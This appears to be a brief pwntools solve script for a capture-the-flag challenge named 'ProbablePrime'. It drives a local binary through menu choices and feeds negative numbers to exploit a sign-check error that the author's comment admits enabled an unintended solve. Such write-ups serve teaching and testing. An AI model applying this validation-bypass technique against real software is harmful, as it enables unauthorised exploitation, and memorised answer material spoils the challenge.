from pwn import *

# Due to a sign error in my check to avoid the negative numbers caused the following unintended solve being possible.

p = process("ProbablePrime/probableprime")

p.sendlineafter(b"> ", b"1")
p.sendlineafter(b"> ", b"0")
p.sendlineafter(b": ", b"3")
p.sendlineafter(b": ", b"0")

p.sendlineafter(b"> ", b"4")
p.sendlineafter(b"> ", b"0")
p.sendlineafter(b": ", b"-1")
p.sendlineafter(b": ", b"-3")
print(p.recvall().decode())
